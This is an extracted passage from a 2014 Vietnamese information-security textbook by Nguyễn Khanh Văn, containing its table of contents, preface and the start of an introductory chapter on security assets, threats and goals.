# Giáo trình cơ sở an toàn thông tin - thầy Nguyễn Khanh Văn.pdf

- doc_id: `is-textbook`
- nguồn: `information-security/textbooks/Giáo trình cơ sở an toàn thông tin - thầy Nguyễn Khanh Văn.pdf`
- loại: textbook
- số trang: 226
- origin: extracted (tự động, nguyên văn)


## Trang 1
<a id="p1"></a>

ĐẠI HỌC BÁCH KHOA HÀ NỘI
Cơ sở An toàn Thông
tin
Sách Giáo trình
Nguyễn Khanh Văn
Hà nội - 2014


## Trang 2
<a id="p2"></a>

Cơ sở An toàn Thông tin – 2014
1 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
LỜI MỞ ĐẦU.............................................................................................. 8
CHƯƠNG MỞ ĐẦU.................................................................................10 tổng quan về an toàn thông tin và giới thiệu giáo trình.......................................10
A. Một tiếp cận khái quát & tổng thể trong xây dựng một giải pháp ATTT.....11
A.1 Mục tiêu và nguyên tắc chung cuả ATBM (an toàn & bảo mật - security).12
A.2 Phân loại các đe dọa...................................................................................13
A.3 Chính sách và cơ chế ..................................................................................15
A.4 Kiểm tra và Kiểm soát.................................................................................16
A.5 Xung quanh chủ đề điều hành (operational issues) ...................................17
A.6 Vòng đời an toàn thông tin ........................................................................18
B. Nền tảng cơ sở của người kỹ sư an toàn thông tin...........................................19
Quan điểm xây dựng và cấu trúc chung của giáo trình ....................................20
Các nội dung cơ bản của giáo trình ..................................................................21
PHẦN I. CƠ SỞ LÝ THUYẾT MẬT MÃ VÀ ỨNG DỤNG..................24
CHƯƠNG 1 ...............................................................................................24
Các khái niệm cơ sở & hệ mã cổ điển..................................................................24
1.1 Các khái niệm cơ sở ........................................................................................24
1.1.1 Những kỷ nguyên quan trọng trong ngành mật mã ................................25
1.1.2 Mô hình truyền tin mật cơ bản................................................................26
1.1.3 Hệ thống mật mã đối xứng (Symmetric Key Cryptosystem - SKC)...........27
1.1.4 Hệ thống mật mã khóa công khai hay phi đối xứng (Public Key
Cryptosystem – PKC)....................................................................................................28
1.1.5 Đánh giá tính bảo mật của các hệ mật mã. .............................................29
1.2 Một số hệ mật mã cổ điển..............................................................................32
1.2.1 Mật mã một bảng thế (Monoalphabetic cipher).....................................32
1.2.2 Phân tích giải mã theo phương pháp thống kê ( Statistical cryptanalysis)
.....................................................................................................................................35
1.2.3 Phương pháp bằng phẳng hoá đồ thị tần suất ........................................38
1.2.4 Vigenere cipher........................................................................................40
1.2.5 One-time-pad (Vernam cipher) ...............................................................42
★
1.3 Lý thuyết về sự bí mật tuyệt đối (Shannon)................................................43
1.3.1 Bí mật tuyệt đối là gì?..............................................................................43
1.3.2 Khái niệm bí mật tuyệt đối ......................................................................46
1.3.3 Đánh giá mức độ bảo mật của một cipher. .............................................47


## Trang 3
<a id="p3"></a>

Cơ sở An toàn Thông tin – 2014
2 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Câu hỏi và bài tập .................................................................................................50
CHƯƠNG II...............................................................................................52
Mật mã khối và mật mã khóa đối xứng ...............................................................52
2.1 Khái niệm và nguyên lý thiết kế cơ sở ............................................................52
2.1.1 Khái niệm vòng lặp ..................................................................................54
2.2 Chuẩn mật mã DES..........................................................................................56
2.2.1 Lịch sử của DES ........................................................................................56
2.2.2 Thuật toán và lưu đồ hoạt động của DES ................................................57
★
2.2.3 Các điểm yếu của DES..........................................................................61
2.2.4 Tấn công bằng phương pháp vét cạn (hay là brute-force attack) ...........62
★
2.2.5 Tăng kích thước khóa của DES.............................................................63
★
2.2.6 Các dạng tấn công khác .......................................................................64
2.3 Các hệ mật mã khối khác................................................................................64
2.3.1 Các mật mã khối khác (Cho đến năm 1999) ............................................64
2.3.2 Mật mã AES .............................................................................................64
2.4 Các chế độ sử dụng Mã khối...........................................................................65
2.4.1 Chế độ bảng tra mã điện tử (Electronic code book - ECB) ......................65
2.4.2 Chế độ mã móc xích (Cipher Block Chaining - CBC).................................66
2.4.3 Chế độ Mã phản hồi k-bit (k-bit Cipher Feedback Mode - CFB) ..............67
2.4.4 Chế độ mật mã kết quả phản hồi (Output Feedback Mode – OFB).........67
2.4.5 Chế độ mật mã con đếm (Counter mode – CTR).....................................68
2.5 Câu hỏi và bài tập ...........................................................................................70
CHƯƠNG III .............................................................................................71
Hê thống mật mã khóa công khai ........................................................................71
3.1 Giới thiệu ........................................................................................................71
Nguyên tắc cấu tạo một hệ PKC sử dụng cửa bẫy (trapdoor) ..........................73
3.2 Merkle-Hellman Trapdoor Knapsack (Cửa bẫy dựa trên bài toán đóng thùng)
.........................................................................................................................................74
3.2.1 Bài toán đóng thùng ................................................................................74
3.2.2 Thuật toán Merkle-Hellman ....................................................................75
3.2.2 Tấn công vũ lực (Brute Force Attack).......................................................76
3.2.3 Sự đổ vỡ của giải pháp dùng Knapsack (1982-1984)...............................77
3.2.4 Thuật toán tìm giá trị nghịch đảo theo modul đồng dư ..........................77
3.3 Hệ thống khóa công khai RSA .........................................................................79
3.3.1 Ý tưởng (Motivation) ...............................................................................79


**Bảng (nhận dạng tự động):**

| Câu hỏi và bài tập ................................................................................................. 50 |  |
|---|---|
| CHƯƠNG II ............................................................................................... 52 |  |
| Mật mã khối và mật mã khóa đối xứng ............................................................... 52 |  |
| 2.1 Khái niệm và nguyên lý thiết kế cơ sở ............................................................ 52 |  |
|  | 2.1.1 Khái niệm vòng lặp .................................................................................. 54 |
| 2.2 Chuẩn mật mã DES.......................................................................................... 56 |  |
|  | 2.2.1 Lịch sử của DES ........................................................................................ 56 |
|  | 2.2.2 Thuật toán và lưu đồ hoạt động của DES ................................................ 57 |
|  | ★ 2.2.3 Các điểm yếu của DES .......................................................................... 61 |
|  | 2.2.4 Tấn công bằng phương pháp vét cạn (hay là brute-force attack) ........... 62 |
|  | ★ 2.2.5 Tăng kích thước khóa của DES ............................................................. 63 |
|  | ★ 2.2.6 Các dạng tấn công khác ....................................................................... 64 |
| 2.3 Các hệ mật mã khối khác ................................................................................ 64 |  |
|  | 2.3.1 Các mật mã khối khác (Cho đến năm 1999) ............................................ 64 |
|  | 2.3.2 Mật mã AES ............................................................................................. 64 |
| 2.4 Các chế độ sử dụng Mã khối ........................................................................... 65 |  |
|  | 2.4.1 Chế độ bảng tra mã điện tử (Electronic code book - ECB) ...................... 65 |
|  | 2.4.2 Chế độ mã móc xích (Cipher Block Chaining - CBC) ................................. 66 |
|  | 2.4.3 Chế độ Mã phản hồi k-bit (k-bit Cipher Feedback Mode - CFB) .............. 67 |
|  | 2.4.4 Chế độ mật mã kết quả phản hồi (Output Feedback Mode – OFB)......... 67 |
|  | 2.4.5 Chế độ mật mã con đếm (Counter mode – CTR) ..................................... 68 |
| 2.5 Câu hỏi và bài tập ........................................................................................... 70 |  |
| CHƯƠNG III ............................................................................................. 71 |  |
| Hê thống mật mã khóa công khai ........................................................................ 71 |  |
| 3.1 Giới thiệu ........................................................................................................ 71 |  |
|  | Nguyên tắc cấu tạo một hệ PKC sử dụng cửa bẫy (trapdoor) .......................... 73 |
| 3.2 Merkle-Hellman Trapdoor Knapsack (Cửa bẫy dựa trên bài toán đóng thùng) |  |
| ......................................................................................................................................... 74 |  |
|  | 3.2.1 Bài toán đóng thùng ................................................................................ 74 |
|  | 3.2.2 Thuật toán Merkle-Hellman .................................................................... 75 |
|  | 3.2.2 Tấn công vũ lực (Brute Force Attack)....................................................... 76 |
|  | 3.2.3 Sự đổ vỡ của giải pháp dùng Knapsack (1982-1984). .............................. 77 |
|  | 3.2.4 Thuật toán tìm giá trị nghịch đảo theo modul đồng dư .......................... 77 |
| 3.3 Hệ thống khóa công khai RSA ......................................................................... 79 |  |
|  | 3.3.1 Ý tưởng (Motivation) ............................................................................... 79 |


## Trang 4
<a id="p4"></a>

Cơ sở An toàn Thông tin – 2014
3 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3.3.2 Thuật toán RSA .......................................................................................80
3.3.3 Một số ứng dụng cơ bản (của các hệ thống mật mã khóa công khai nói chung) ..........................................................................................................................81
★
3.3.4 Một số vấn đề xung quanh thuật toán RSA .........................................82
★
3.3.5 Điểm yếu của giải thuật RSA................................................................85
★
3.3.6 Đánh giá về an toàn của thuật toán RSA .............................................86
★
3.4 Một số hệ PKC khác ....................................................................................87
3.4.1 Hệ Rabin...................................................................................................87
3.4.2 Hệ El-Gamal .............................................................................................88
Câu hỏi và bài tập .................................................................................................90
CHƯƠNG IV..............................................................................................92
Chữ ký điện tử và hàm băm ................................................................................92
4.1 Các khái niệm và nguyên lý thiết kế cơ sở ......................................................92
4.1.1 Sơ đồ chữ ký cơ bản ................................................................................93
4.1.2 Các ứng dụng của chữ ký điện tử ............................................................93
4.1.3 Nhược điểm của hệ chữ ký cơ sở ............................................................94
4.2 Hàm băm và ứng dụng chữ ký điện tử ...........................................................95
4.2.1 Đụng độ ...................................................................................................97
4.2.2 Birthday attack.........................................................................................97
4.3 Các kỹ thuật làm hàm băm ...........................................................................100
4.3.1 Các hàm băm chế từ hệ SKC ..................................................................100
4.3.2 Các hàm băm dựa trên các phép toán số học đồng dư.........................101
4.3.3 Các hàm băm được chế tạo đặc biệt .....................................................101
★
4.5 Các hệ chữ ký khác RSA ............................................................................102
4.5.1 El-Gamal.................................................................................................102
★
4.6 Các hệ DS đặc biệt.....................................................................................103
4.6.1 Chữ ký mù (Blind signature) ..................................................................103
4.6.2 Group signature.....................................................................................106
4.6.3 Undeniable signature ............................................................................106
4.6.4 Multisignature (Đồng ký).......................................................................106
4.6.5 Proxy signature (chữ ký uỷ nhiệm) ........................................................107
Câu hỏi và bài tập mở rộng.................................................................................108
CHƯƠNG V............................................................................................ 109
Quản lý khóa ..................................................................................................... 109


## Trang 5
<a id="p5"></a>

Cơ sở An toàn Thông tin – 2014
4 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
5.1 Xác lập và trao chuyển khóa bí mật trong SKC ............................................110
5.1.1 Khóa phiên.............................................................................................110
5.1.2 Trao chuyển xác lập khóa đối xứng sử dụng người trung gian tin cậy ..111
5.1.3 Sự cố mất khóa phiên cũ và giải pháp phòng vệ ...................................112
★
5.1.4. Giao thức Kerberos...........................................................................113
★
5.1.5 Vấn đề sinh khóa ...............................................................................115
5.2 Dùng PKC để trao chuyển khoá bí mật .........................................................115
5.2.1 Phương án thứ nhất ..............................................................................116
5.2.2 Phương án thứ hai: phương án bắt tay ba bước Needham-Schroeder 116
5.3 Hạ tầng khóa mật mã công khai (Public Key Infrastructure) ........................117
5.3.1 Khuyến nghị về một cơ chế chứng thực của ISO (ISO Authentication
Framework - X.509)....................................................................................................117
5.3.2 Vấn đề thẩm định chứng chỉ khóa công khai.........................................119
★
5.4 Giao thức thống nhất khoá Diffie-Hellman...............................................120
Câu hỏi và bài tập ...............................................................................................122
PHẦN II. KIỂM SOÁT HỆ THỐNG.................................................... 124
CHƯƠNG VI........................................................................................... 124
Xác thực............................................................................................................ 124
6.1 Khái niệm cơ bản ..........................................................................................124
6.1.1 Định nghĩa hệ xác thực ..........................................................................125
6.2 Sử dụng Mật khẩu.........................................................................................125
6.2.1 Tấn công Mật Khẩu................................................................................127
6.2.2 Các cơ chế phòng vệ..............................................................................128
6.3 Thách thức – Đáp ứng...................................................................................130
6.4 Xác thực qua sinh trắc ..................................................................................130
6.5 Xác thực qua địa điểm ..................................................................................131
6.6 Phối hợp nhiều phương pháp.......................................................................132
★
6.7 Tấn công mật khẩu trên đường truyền.....................................................132
Câu hỏi và bài tập ...............................................................................................133
CHƯƠNG VII......................................................................................... 135
Điều khiển truy nhập......................................................................................... 135
7.1 Khái niệm cơ bản ..........................................................................................135
7.2 Ma trận điều khiển truy nhập.......................................................................136


## Trang 6
<a id="p6"></a>

Cơ sở An toàn Thông tin – 2014
5 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
7.2.1 Khái niệm chung ....................................................................................136
7.2.2 Danh sách quyền truy nhập (Access Control List: ACL)..........................138
7.2.3 Danh sách năng lực (capabilility list) .....................................................139
7.3 Mô hình Harrison-Ruzzo-Ullman và Điều khiển Truy nhập Tùy nghi ............140
7.3.1 Mô hình Harrison-Ruzzo-Ullman (HRU).................................................140
7.3.2 Điều khiển truy nhập tùy nghi (Discretionary Access Control – DAC) ...142
7.4 Điều khiển truy nhập cưỡng chế (Mandatory Access Control – MAC) .........142
7.4.1 Mô hình Bell- LaPadula (BLP).................................................................145
7.5 Điều khiển truy nhập dựa vai trò (Role-Based Access Control – RBAC)........146
7.5.1 Mô hình cơ sở RBAC0
.............................................................................148
7.5.1 Mô hình cơ sở RBAC1
.............................................................................149
★
7.6 Case Study: Điều khiển truy nhập trong hệ điều hành Unix.....................150
7.6.1 Tổ chức của các file dữ liệu và dữ liệu điều khiển.................................150
7.6.2 Chủ thể, sự đại diện và đặc quyền.........................................................151
Câu hỏi và bài tập ...............................................................................................153
PHẦN III. KHẢO SÁT MỘT SỐ LĨNH VỰC CỤ THỂ TRONG THỰC
TẾ....................................................................................................................... 155
CHƯƠNG VIII........................................................................................ 155
An toàn trên Internet ........................................................................................ 155
8.1 tổng quan......................................................................................................155
8.2 An toàn với giao thức mạng..........................................................................157
8.2.1 Khái niệm chung ....................................................................................157
8.2.2 Tầng giao vận và tấn công DOS bằng dòng thác SYN.............................158
8.2.3. Một số giải pháp cho tấn công DOS trên TCP .......................................160
8.2.4. Tấn công vào điều khiển tắc nghẽn TCP ...............................................161
8.3 Bảo mật truyền tin tầng IP: giải pháp ipsec ..................................................162
8.3.1. Mối liên kết an toàn (security association)...........................................163
8.3.2. Giao thức AH (Authentication Header) ................................................163
8.3.3 Giao thức đóng gói an toàn ESP ............................................................164
8.4 Bảo mật tầng TCP: họ giao thức SSL/TLS .....................................................166
8.4.1 Kiến trúc và các khái niệm cơ bản .........................................................166
8.4.2 Giao thức SSL Record protocol ..............................................................168
8.4.3 Giao thức bắt tay Handshake protocol..................................................169
8.5 phòng vệ cho hệ thống kết nối mạng ...........................................................171
8.5.1 Bức tưởng lửa........................................................................................172
8.5.2 Mạng riêng ảo........................................................................................173


## Trang 7
<a id="p7"></a>

Cơ sở An toàn Thông tin – 2014
6 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
8.5.3 Hệ thống dò tìm đột nhập .....................................................................175 câu hỏi và Bài tập................................................................................................178
CHƯƠNG IX........................................................................................... 181
Mã độc và an toàn phần mềm........................................................................... 181
9.1 Khái niệm mã độc .........................................................................................181
9.1.1 Backdoor................................................................................................182
9.1.2 Bom logic ...............................................................................................182
9.1.3 Ngựa Trojan ...........................................................................................182
9.2 Virus máy tính...............................................................................................183
9.2.1 Định nghĩa, cấu trúc và cách thức hoạt động ........................................183
9.2.1 Các loại virus..........................................................................................184
9.3 Sâu máy tính (worm).....................................................................................185
9.3.1 Định nghĩa, cấu trúc và cách thức hoạt động ........................................185
9.3.1 Sâu Morris..............................................................................................185
9.4 Lỗi tràn bộ đệm (Buffer overflow) ................................................................186
9.5 Tổng quan về an toàn ứng dụng Web...........................................................189
9.5.1 Một số nguy cơ phổ biến đối với ứng dụng Web ..................................190
9.5.2 Một số quan sát đối với đảm bảo an toàn trong cộng đồng xây dựng web tại Việt năm trong giai đoạn 2006-2010 ....................................................................190
★
9.6 Giới thiệu tấn công Cross-Site Scripting (XSS)...........................................192
9.6.1. Khái niệm..............................................................................................192
9.6.2 Phân loại ................................................................................................192
★
9.7 Giới thiệu tấn công SQL Injection .............................................................195
9.7.1 Khái niệm...............................................................................................195
9.7.2 Stored procedure...................................................................................196
9.7.3 Khai thác thông tin dựa vào các thông điệp lỗi .....................................197
Câu hỏi và bài tập ...............................................................................................199
PHẦN IV. ĐỌC THÊM.......................................................................... 200
★
CHƯƠNG X ...................................................................................... 200
Giao thức mật mã và ứng dụng......................................................................... 200
10.1 Tổng quan ...................................................................................................200
10.1.1 Định nghĩa và thuộc tính......................................................................200
10.1.2 Mục đích của các protocols .................................................................201


## Trang 8
<a id="p8"></a>

Cơ sở An toàn Thông tin – 2014
7 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
10.1.3 Các bên tham gia vào protocol (the Players).......................................202
10.2 Phân loại protocols .....................................................................................203
10.2.1 Protocols có người trọng tài................................................................203
10.2.2 Protocols có người phân xử.................................................................205
10.2.3 Protocol tự xử (Self-enforcing protocol) .............................................206
10.3 Các dạng tấn công đối với protocols...........................................................207
10.4 Nhìn lại một số giao thức mật mã đã học...................................................208
10.5 Một số giao thức căn bản và nâng cao .......................................................209
10.5.1 Trao đổi tin mật không cần trao đổi khóa (Shamir 3-pass protocol)...209
10.5.2 Giao thức thống nhất khoá Diffie-Hellman..........................................211
10.5.3 Zero-knowledge protocols...................................................................212
10.6 Ứng dụng: giới thiệu về thanh toán điện tử...............................................214
10.6.1 Tổng quan về thanh toán điện tử........................................................216
10.6.3 Mô hình trả sau (Pay - now / Pay - later).............................................217
Người bán.......................................................................................................217
10.6.4 Mô hình trả trước................................................................................218
10.6.5 Sơ lược về mô hình tiền mặt điện tử (Electronic Cash).......................219
Câu hỏi và bài tập ...............................................................................................222
TÀI LIỆU THAM KHẢO ...................................................................... 224
Sách tham khảo chính.........................................................................................224
Các tài liệu khác ..................................................................................................224


## Trang 9
<a id="p9"></a>

Cơ sở An toàn Thông tin – 2014
8 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Lời Mở Đầu
Với sự phát triển bùng nổ hiện nay của công nghệ thông tin và ứng dụng trong đời sống, đặc biệt là các hệ thống mạng truyền tin và các hệ thống thương mại điện tử, các vấn đề về an toàn và bảo mật trở nên có tầm quan trọng thời sự. Trước kia mục đích chủ đạo trong thiết kế một hệ thống thông tin là làm sao cho hệ thống được đảm bảo các chức năng làm việc, chạy tốt, ít lỗi và dễ phát triển, dễ kết nối với các hệ thống khác. Riêng các vấn đề này cũng đủ làm đau đầu các nhà thiết kế, vì thế an toàn bảo mật là mối quan tâm thứ yếu (mặc dù vẫn được nêu cao trong giấy tờ). Tuy nhiên với xu hướng xích lại gần nhau của cả thế giới, công việc của mỗi cơ sở mỗi doanh nghiệp không còn là việc “bếp núc của từng nhà” nữa. Các mạng truyền thông diện rộng đã cho mỗi cơ quan tổ chức mở cửa kết nối, giao tiếp với các cơ sở bạn bè khắp nơi nhưng cũng vì thế mà tạo cơ hội cho các hàng xóm “thù địch" thường xuyên tìm cách "dòm ngó" và "quấy phá". Câu hỏi ngược bây giờ là liệu một hệ thống thông tin có đáng được đánh giá cao hay không nếu nó không được bảo vệ để chống lại đủ mọi loại tấn công và xâm nhập của kể cả kẻ địch bên ngoài lẫn gián điệp bên trong? Với nhiều hệ thống quan trọng, thực sự bài toán an toàn bảo mật được đặt lên hàng đầu với chi phí lên tới 60% chi phí tổng thể. Qua đó chúng ta thấy một nhiệm vụ thường xuyên của các kỹ sư tin học là nắm vững và trau dồi các kiến thức về an toàn bảo mật thông tin, nhằm hướng tới thiết kế và xây dựng các phần mềm tốt hơn, an toàn hơn.
Giáo trình “Cơ sở An toàn Thông tin” này được soạn cho đối tượng là sinh viên các đại học kỹ thuật của các năm cuối và có thể sử dụng cho cả năm đầu cao học. Tác giả hy vọng thông qua giáo trình này sẽ cung cấp một tiếp cận tổng thể tới các khái niệm cơ bản về các vấn đề xung quanh bảo vệ các hệ thống tin học (HTTH). Đồng thời các kiến thức cụ thể về các lĩnh vực riêng trong an toàn và bảo mật máy tính (computer securrity) cũng được giới thiệu ở mức độ tiêm cận chuyên sâu; qua đó người đọc có được một hình dung cụ thể tuy còn chưa đầy đủ toàn diện về các chủ đề nghiên cứu chính trong lĩnh vực.
Trong khuổn khổ của một giáo trình cơ sở, tác giả sẽ tập trung vào diễn giải cặn kẽ những kiến thức cơ bản và then chốt, với mức ưu tiên cao hơn so với các kỹ thuật chuyên sâu hơn và các phần mở rộng. Tác giả đặc biệt chú ý tới việc trình bày kỹ lưỡng các kiến thức cơ bản của lý thuyết mật mã, một lĩnh vực khó đối với các học viên ngành CNTT, thông qua một tiếp cận mang tính truyền thống, nhưng vẫn có tính hiện


## Trang 10
<a id="p10"></a>

Cơ sở An toàn Thông tin – 2014
9 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội đại thể hiện qua việc liên tục kết nối với các bài toán thực tế hiện nay. Những vấn đề được chọn trình bày kỹ lưỡng đều thuộc về cơ sở của lĩnh vực, những phần mang tính nâng cao thường được điểm qua hoặc đưa ra như những câu hỏi và bài tập mở rộng.
Về lý thuyết mật mã, một nền tảng căn bản của an toàn thông tin (ATTT), các khái niệm cơ bản sẽ được đề cập bao gôm: hệ mã hoá đối xứng, mã hoá phi đối xứng
(khóa công khai), hàm băm, chữ ký điện tử... Các mô hình phát triển hơn sẽ được giới thiệu là vấn đề trao chuyển khoá và giao thức mật mã (cryptographic protocol). Bên cạnh đó các nền tảng cơ sở khác của ATTT như xác thực (authentication), điều khiển quyền truy nhập (access control), các mô hình an toàn mạng, mã độc và tấn công lợi dụng cũng là các chủ đề trọng tâm.
Giáo trình này được đưa xuất bản lần đầu nên không tránh khỏi những khiếm khuyết nhất định, tuy nhiên nó cũng là kết quả của sự tổng hợp các kiến thức và kinh nghiệm của nhiều năm giảng dạy của tác giả tại Đại học Bách Khoa Hà nội về chủ đề
An toàn thông tin (bắt đầu từ năm 1998). Đặc biệt, do tính gấp rút của thời gian, một số phần trình bày là tài liệu giảng dạy đã được viết từ những năm 1998-2000, nên nội dung có thể chưa hoàn toàn cập nhật, hoặc cô đọng hơn các phần khác, thiếu các diễn giải chi tiết, nhiều vấn đề chỉ nêu mà chưa minh hoạ. Chúng tôi hy vọng sẽ bổ sung và làm tốt hơn trong các lần tái bản sau.
Mong thu nhận được thật nhiều ý kiến đóng góp cụ thể của các bạn độc giả. Ý kiến gửi về xin chuyển qua địa chỉ cơ quan hoặc các địa chỉ E-mail sau:
TS. Nguyễn Khanh Văn
601- nhà B1, Bộ môn Công nghệ Phần mềm
Viện Công Nghệ Thông tin & Truyền Thông
Đại học Bách Khoa Hà nội, 1 Đại Cồ Việt, Hà nội, Việt nam
Email: [email đã ẩn]; [email đã ẩn]
Xin Cám Ơn Bạn Đọc!


## Trang 11
<a id="p11"></a>

Cơ sở An toàn Thông tin – 2014
10 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Chương Mở Đầu
TỔNG QUAN VỀ AN TOÀN THÔNG TIN VÀ GIỚI
THIỆU GIÁO TRÌNH
An toàn thông tin (ATTT) đang phát triển nhanh chóng, trở thành một chuyên ngành lớn của Khoa học Máy tính hay Công nghệ Thông tin nói chung. Đào tạo ở mức chuyên gia về an toàn thông tin trong chương trình đại học có lẽ đòi hỏi một nhóm các môn riêng, hay một chương trình chuyên ngành riêng; ở nước ta cũng đã có nơi có trường đại học tổ chức bộ môn An toàn thông tin. Trong một chương trình đại học chung cho Công nghệ Thông tin, kiến thức nền tảng về An toàn thông tin đã trở nên một trong những cơ sở căn bản không thể thiếu được. Tuy nhiên có những khó khăn nhất định trong việc thiết kế một môn cơ sở bao hàm chung các kiến thức cần thiết của
ATTT.
Các vấn đề cụ thể của ATTT như an ninh mạng, an toàn phần mềm nói chung hay ứng dụng web, … đã trở thành những vấn đề nóng, thường ngày ở các công ty tin học. Vì vậy các công ty chờ đợi mỗi một kỹ sư tin học loại khá phải nắm vững được cách tiếp cận và giải quyết sao cho phù hợp thực tế và hiệu quả. Đặc biệt là người kỹ sư chuyên gia cần nắm được lĩnh vực với cách nhìn phân tích đầy đủ theo tiếp cận trên- xuống (top-down). Điều này đáng tiếc là kiến thức cơ sở bậc đại học không thể giúp ngay được.
Theo truyền thống của học thuật nói chung và giảng dạy đại học nói riêng, các sách giáo khoa và chương trình môn học thường được xây dựng theo tiếp cận dưới-lên
(bottom-up). Trong đó, các kiến thức cơ sở thuần túy học thuật thường được giới thiệu trước; chỉ khi các kiến thức cơ sở (phần lớn mang tính hàn lâm, khoa học) đã được giới thiệu bài bản, các chủ đề mang tính ứng dụng, giải quyết các bài toán nảy sinh trực tiếp từ thực tế mới có thể được trình bày, nhằm giải quyết thấu đáo và cung cấp cơ sở lập luận khoa học chặt chẽ cho các giải pháp. Tuy nhiên do thời lượng chương trình là khá ngắn so với khối lượng kiến thức cơ sở (mang tính hàn lâm) yêu cầu bắt buộc, phần chủ đề nâng cao, mang tính hướng thực tế, ứng dụng thường trở nên eo hẹp, lép vế, khó đem lại sức sống thực tế như mong muốn.


## Trang 12
<a id="p12"></a>

Cơ sở An toàn Thông tin – 2014
11 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Qua quá trình giảng dạy tương đối lâu năm, chúng tôi nhận thức rõ những bất cập trên. Thậm chí với xu hướng chung là sự phát triển nhanh của lĩnh vực và tính nóng của nó, khó có một tiếp cận hợp lý, đẹp đẽ để thỏa mãn cả 2 xu hướng yêu cầu này. Nhiệm vụ của chương mở đầu này chính là nhằm để phần nào giải quyết bất cập này, đưa ra một bức tranh chung tương đối phù hợp vừa cho thấy sự cần thiết phải nắm được nhu cầu thực tế về ATTT (tiếp cận trên-xuống) vừa giới thiệu khái quát về phương thức hàn lâm truyền thống mà giáo trình này đi theo (tiếp cận dưới-lên).
Chương mở đầu này được thể hiện trong hai phần với mục đích ứng tạo sự nối ghép nói trên. Trong phần thứ nhất, chúng ta làm quen với các khái niệm khái quát chung để có một cái nhìn tổng thể về lĩnh vực. Để có một cái nhìn bao quát ta sẽ thử thâm nhập vào lĩnh vực trong vai trò như một chuyên gia cấp cao, một kiến trúc sư an toàn thông tin, người có trách nhiệm phải xây dựng một giải pháp an toàn tổng thể cho một hệ thống tin học. Với cách tiếp cận này, người đọc sẽ được trang bị một tầm nhìn bao quát, dần phát triển khả năng đọc các tình huống thực tế, và trên cơ sở đó có thể chủ động liên hệ các kiến thức học thuật và kỹ thuật cụ thể ở các chương sau vào các bài toán thực tế. Đây chính là cách nhìn theo tiếp cận trên-xuống yêu cầu khi làm thực tế đã nói ở trên.
Phần sau của chương sẽ mô tả một bức tranh tổng quan về nền tảng học vấn cơ sở mà một sinh viên tốt nghiệp đại học kỹ thuật cần trang bị về an toàn thông tin.
Chúng tôi sẽ giới thiệu với bạn đọc về các nền tảng học thuật cơ sở của an toàn thông tin ở dạng khái quát nhất. Bên cạnh đó, chúng tôi thể hiện quan điểm xây dựng giáo trình và giới thiệu các nội dung trình bày chính của giáo trình. Qua đó chúng tôi sẽ có cơ hội chia sẻ những lý do về cách xây dựng và tầm quan trọng của các khối kiến thức được chọn lựa để đưa vào giáo trình cơ sở này.
Theo quan điểm riêng của chúng tôi, sự có mặt của chương Mở đầu này sẽ đem lại lợi ích nhiều nhất cho các bạn đọc tự học, giúp các bạn mặc dù thiếu tiếp xúc với môi trường chuyên môn, thầy giáo, vẫn có thể tự tìm tòi được những mối liên hệ của những kiến thức cơ sở hàn lâm với các bài toán cụ thể thực tế.
A. MỘT TIẾP CẬN KHÁI QUÁT & TỔNG THỂ TRONG XÂY
DỰNG MỘT GIẢI PHÁP ATTT
Chúng ta hãy tìm hiểu khái niệm "bảo vệ hệ thống". Ở đây ta có thể đặt ra một số câu hỏi như: “Hệ thống là gì?”, “Cái gì trong hệ thống cần phải bảo vệ?”, “Bảo vệ khỏi cái gì?” và “Bảo vệ bằng cách nào?”. Có thể trả lời tóm tắt như sau. Ở đây đối tượng hệ thống chủ yếu ta quan tâm là các hệ thống thông tin (HTTT), với các tài sản


## Trang 13
<a id="p13"></a>

Cơ sở An toàn Thông tin – 2014
12 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
(assets) cần phải bảo vệ để chống lại những mối đe dọa những mối đe doạ (threats), thông qua các biện pháp ngăn chặn (BPNC), tức là các công cụ điều khiển (control).
Hiệu quả của các BPNC được đánh giá thông qua chi phí (cost) của chúng và kết quả thu được. Chúng ta hãy điểm qua ý nghĩa cụ thể của các khái niệm này.
Tài sản: Hệ thống máy tính là một tập hợp gồm các thành phần của phần cứng, phần mềm và dữ liệu. Mỗi thành tố là một tài sản cần bảo vệ. Như vậy tài sản ở đây có thể là thiết bị, chương trình cài đặt và các dữ liệu làm việc được tích lũy qua thời gian.
Mối đe doạ: là khả năng có thể bị tấn công, bị khai thác vào những điểm yếu của hệ thống. Có 3 hình thức chính như sau
- Phá hoại: trong đó một tài sản nào đó bị làm mất giá trị. Ví dụ như: phá hỏng một thiết bị phần cứng hay xoá một chương trình cài đặt.
- Can thiệp (interrception): tài sản bị truy nhập trái phép bởi những người không có thẩm quyền. Ví dụ: nghe trộm trên mạng (wiretapping network), sao chép trái phép. Những tấn công này thông thường rất khó phát hiện.
- Sửa đổi: các tài sản bị sửa đổi, đánh tráo trái phép. Ví dụ: sửa đổi dữ liệu trong các
CSDL hoặc đang trên đường truyền qua mạng.
Các thiệt hại gây ra bởi các tấn công đối với phần mềm và dữ liệu có thể dễ dàng phát hiện thông qua các dấu hiện như việc chương trình treo khi chạy hoặc dữ liệu hỏng. Tuy nhiên cũng có khi rất khó phát hiện khi đối phương cố tình không để lại dấu vết (trường hợp các virus "mìn hẹn giờ"). Những loại này có thể phát hiện được do những các hiệu ứng hãy bằng các chương trình kiểm tra thường xuyên.
Vậy một chuyên gia chủ trì xây dựng một giải pháp ATTT cho một hệ thống tin học của một doanh nghiệp cụ thể, sẽ cần phải thực hiện các bước công việc như thế nào? Trước nhất, chuyên gia này cần phân tích khảo sát và nắm vững các mục tiêu cụ thể của bài toán ATBM cho hệ thống của mình.
A.1 Mục tiêu và nguyên tắc chung cuả ATBM (an toàn & bảo mật - security)
Có ba mục tiêu cơ bản của an toàn và bảo mật (ATBM) các hệ thống tin học:
1. Đảm bảo tính bí mật (Cofidentiality): đảm bảo tài sản không thể bị truy nhập trái phép bởi những người không có thẩm quyền.
